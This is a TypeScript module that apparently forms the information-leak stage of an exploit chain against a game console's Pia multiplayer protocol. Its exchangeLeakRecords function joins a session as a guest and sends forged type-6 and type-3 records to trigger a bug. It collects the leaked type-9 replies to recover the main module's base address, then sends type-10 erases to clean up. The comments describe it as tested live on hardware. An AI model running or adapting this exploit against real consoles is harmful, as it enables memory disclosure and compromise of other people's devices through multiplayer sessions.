/**
 * Drives bug 1 over an already-seated `GuestSession`: the
 * forged type-6, the type-3 join that triggers the echo, the type-9 replies it collects, and the
 * type-10 cleanup erases (unverified on hardware, but the live-proven run sent them and left the
 * console healthy for the next run).
 */
import { pia6, port2 } from '../pia/index.ts';
import { confirmMainBase, type Type9Entry } from '../entry/index.ts';
import type { GuestSession } from './guestSession.ts';
import { deadline, trace } from '../log.ts';
import { buildType10Erase, buildType6Leak, DEFAULT_LEAK_KEY, parseType9, type BuildType6LeakOptions } from './leakAttack.ts';

export interface ExchangeLeakRecordsOptions {
  key?: number;
  /** Delay between the type-6 and the type-3 join (`--leak-gap`; the runbook uses 0.3 s). */
  gapMs?: number;
  /** How long to wait for the console's channel table before giving up on the leak. */
  gameChannelTimeoutMs?: number;
  /** How long to wait for slot-K replies before giving up and cleaning up anyway. */
  cleanupTimeoutMs?: number;
  /** How long to wait after the last reply before deciding the burst is over. */
  cleanupQuietMs?: number;
  /** Send the type-10 erases afterward (default true; see this module's header). */
  cleanup?: boolean;
  creatorId?: bigint;
  build?: Omit<BuildType6LeakOptions, 'key'>;
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function randomNonzeroU64(): bigint {
  const bytes = new Uint8Array(8);
  for (;;) {
    crypto.getRandomValues(bytes);
    const value = new DataView(bytes.buffer).getBigUint64(0, false);
    if (value !== 0n) return value;
  }
}

/** Sends the forged type-6/type-3 Pia records over `session` and returns the decoded type-9 replies, ready for `@sv-chain/entry`'s `mainBaseFromLeak`. */
export async function exchangeLeakRecords(session: GuestSession, options: ExchangeLeakRecordsOptions = {}): Promise<Type9Entry[]> {
  const key = options.key ?? DEFAULT_LEAK_KEY;
  const creatorId = options.creatorId ?? randomNonzeroU64();
  const entries: Type9Entry[] = [];
  const seenIds = new Set<bigint>();
  let lastReplyAt = Date.now();

  const unsubscribe = session.onRecord(pia6.PROTO_BROADCAST_RELIABLE, 2, (body) => {
    const parsed = parseType9(body);
    if (!parsed) return;
    for (const entry of parsed) {
      if (entry.key !== key) continue;
      entries.push(entry);
      seenIds.add(entry.id);
      lastReplyAt = Date.now();
    }
  });

  try {
    // Wait for the game channel, not for a stopwatch: the console's own channel
    // table on 0x7c port 1 is what makes port 2 reachable, and a live capture
    // has it 0.089 s after the seat — well before the leak fired there. If it never
    // comes, say so instead of sending into a channel that does not exist.
    await deadline(
      session.gameChannelOpen,
      options.gameChannelTimeoutMs ?? 10000,
      "the console's channel table on 0x7c port 1 (without it the game channel the leak rides on is never open)",
    );

    await session.sendChannel(2, buildType6Leak(creatorId, { key, ...options.build }));
    await sleep(options.gapMs ?? 300);
    await session.sendChannel(2, port2.buildJoin(key));

    const timeoutMs = options.cleanupTimeoutMs ?? 2000;
    const quietMs = options.cleanupQuietMs ?? 500;
    const giveUpAt = Date.now() + timeoutMs;
    while (Date.now() < giveUpAt) {
      await sleep(Math.min(50, Math.max(0, giveUpAt - Date.now())));
      if (entries.length > 0 && Date.now() - lastReplyAt >= quietMs) break;
    }
  } finally {
    unsubscribe();
    // Everything a failed leak needs, in one record: the ids themselves (so a
    // rerun is never needed to re-ask what came back), and the base each one
    // supports under the live rule.
    const confirmed = confirmMainBase(entries);
    trace({
      rec: 'leak-entries',
      key,
      collected: entries.length,
      distinctIds: seenIds.size,
      ids: entries.map((e) => `0x${e.id.toString(16)}`),
      mainBase: confirmed.mainBase === null ? null : `0x${confirmed.mainBase.toString(16)}`,
      confirmed: confirmed.confirmed,
      agreeing: confirmed.agreeing,
      candidates: confirmed.candidates.map((c) => ({
        id: `0x${c.id.toString(16)}`,
        site: `0x${c.site.toString(16)}`,
        base: `0x${c.base.toString(16)}`,
        pac: c.pacApplied,
      })),
      rivals: confirmed.rivals.map((b) => `0x${b.toString(16)}`),
    });
  }

  if (options.cleanup ?? true) {
    const toErase = new Set(seenIds);
    toErase.add(creatorId);
    for (const id of toErase) await session.sendChannel(2, buildType10Erase(key, id));
  }

  return entries;
}
